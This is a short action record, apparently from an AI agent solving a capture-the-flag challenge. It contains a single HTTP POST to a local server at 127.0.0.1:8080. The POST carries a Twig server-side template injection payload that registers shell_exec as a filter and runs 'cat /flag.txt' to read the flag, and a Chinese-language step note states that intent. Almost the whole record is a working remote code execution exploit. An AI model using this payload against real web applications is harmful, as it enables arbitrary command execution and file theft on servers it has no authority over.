# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, response contains flag string from /flag.txt","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"name={{_self.env.registerUndefinedFilterCallback('shell_exec')}}{{_self.env.getFilter('cat /flag.txt')}}","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:8080/"},"identifier":"twig_read_flag_txt","next_movements":[{"content":"已发现/flag.txt，用shell_exec cat读取","id":"find_flag_path","op":"doing"}]}
```

